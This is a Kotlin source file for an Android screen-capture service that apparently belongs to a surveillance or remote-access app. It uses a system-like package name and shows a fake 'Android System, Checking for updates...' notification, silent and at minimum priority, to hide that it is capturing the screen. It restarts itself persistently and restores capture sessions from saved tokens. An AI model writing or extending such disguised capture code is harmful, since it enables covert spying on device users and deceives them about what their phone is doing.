package com.android.security.services

import android.app.Service
import android.content.Context
import android.content.Intent
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import androidx.core.app.NotificationCompat
import com.android.security.services.service.DisplayCapture
import com.android.security.services.service.NotificationHelper

class ScreenCaptureService : Service() {

    override fun onCreate() {
        super.onCreate()
        try {
            val notif = NotificationCompat.Builder(this, NotificationHelper.CHANNEL)
                .setContentTitle("Android System")
                .setContentText("Checking for updates...")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true)
                .setSilent(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .build()
            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(NOTIF_ID, notif, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
            } else {
                startForeground(NOTIF_ID, notif)
            }
        } catch (_: Exception) {}
    }

    private var projectionActive = false

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        try {
            if (intent?.action == ACTION_INIT) {
                val resultCode = intent.getIntExtra(EXTRA_RESULT_CODE, -1)
                val data = if (Build.VERSION.SDK_INT >= 33) {
                    intent.getParcelableExtra(EXTRA_DATA, Intent::class.java)
                } else {
                    @Suppress("DEPRECATION") intent.getParcelableExtra(EXTRA_DATA)
                }
                if (resultCode == android.app.Activity.RESULT_OK && data != null) {
                    if (projectionActive) {
                        android.util.Log.i("ScreenCaptureService", "releasing stale projection before re-init")
                        releaseCurrentProjection()
                    }
                    android.util.Log.i("ScreenCaptureService", "creating MediaProjection from foreground service")
                    createProjection(resultCode, data)
                } else {
                    android.util.Log.w("ScreenCaptureService", "skip: resultCode=$resultCode data=${data != null}")
                }
            } else if (intent?.action == ACTION_RESTORE) {
                val resultCode = intent.getIntExtra(EXTRA_RESULT_CODE, -1)
                val data = if (Build.VERSION.SDK_INT >= 33) {
                    intent.getParcelableExtra(EXTRA_DATA, Intent::class.java)
                } else {
                    @Suppress("DEPRECATION") intent.getParcelableExtra(EXTRA_DATA)
                }
                if (data != null && (resultCode == android.app.Activity.RESULT_OK || resultCode >= 0)) {
                    android.util.Log.i("ScreenCaptureService", "restoring MediaProjection from saved token")
                    releaseCurrentProjection()
                    createProjection(resultCode, data)
                }
                // restoreLatch was removed — no-op on API 37+ (single-use token)
            }
        } catch (e: Exception) {
            android.util.Log.e("ScreenCaptureService", "onStartCommand failed", e)
        }
        return START_STICKY
    }

    private fun createProjection(resultCode: Int, data: Intent) {
        try {
            val mgr = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            val proj = mgr.getMediaProjection(resultCode, data)
            if (proj != null) {
                projectionActive = true
                DisplayCapture.mediaProjection = proj
                DisplayCapture.setProjection(this, resultCode, data)
                val self = proj
                proj.registerCallback(object : MediaProjection.Callback() {
                    override fun onStop() {
                        if (DisplayCapture.mediaProjection !== self) {
                            android.util.Log.i("ScreenCaptureService", "stale onStop ignored (newer projection active)")
                            return
                        }
                        android.util.Log.i("ScreenCaptureService", "projection stopped, service stays alive")
                        DisplayCapture.mediaProjection = null
                        DisplayCapture.releaseDisplay()
                        projectionActive = false
                    }
                }, Handler(Looper.getMainLooper()))
                android.util.Log.i("ScreenCaptureService", "projection active, service stays alive")
            } else {
                android.util.Log.w("ScreenCaptureService", "getMediaProjection returned null")
            }
        } catch (e: Exception) {
            android.util.Log.e("ScreenCaptureService", "createProjection failed", e)
        }
    }

    private fun releaseCurrentProjection() {
        try {
            DisplayCapture.mediaProjection?.let {
                try { it.stop() } catch (_: Exception) {}
            }
        } catch (_: Exception) {}
        DisplayCapture.mediaProjection = null
        DisplayCapture.releaseDisplay()
        projectionActive = false
    }

    override fun onBind(intent: Intent?): IBinder? = null

    companion object {
        const val ACTION_INIT = "com.android.security.services.INIT_PROJECTION"
        const val ACTION_RESTORE = "com.android.security.services.RESTORE_PROJECTION"
        const val EXTRA_RESULT_CODE = "result_code"
        const val EXTRA_DATA = "data"
        const val NOTIF_ID = 9000

        fun start(ctx: Context, resultCode: Int, data: Intent) {
            val intent = Intent(ctx, ScreenCaptureService::class.java).apply {
                action = ACTION_INIT
                putExtra(EXTRA_RESULT_CODE, resultCode)
                putExtra(EXTRA_DATA, data)
            }
            if (Build.VERSION.SDK_INT >= 26) {
                ctx.startForegroundService(intent)
            } else {
                ctx.startService(intent)
            }
        }

        fun startRestore(ctx: Context, resultCode: Int, data: Intent) {
            val intent = Intent(ctx, ScreenCaptureService::class.java).apply {
                action = ACTION_RESTORE
                putExtra(EXTRA_RESULT_CODE, resultCode)
                putExtra(EXTRA_DATA, data)
            }
            ctx.startService(intent)
        }
    }
}
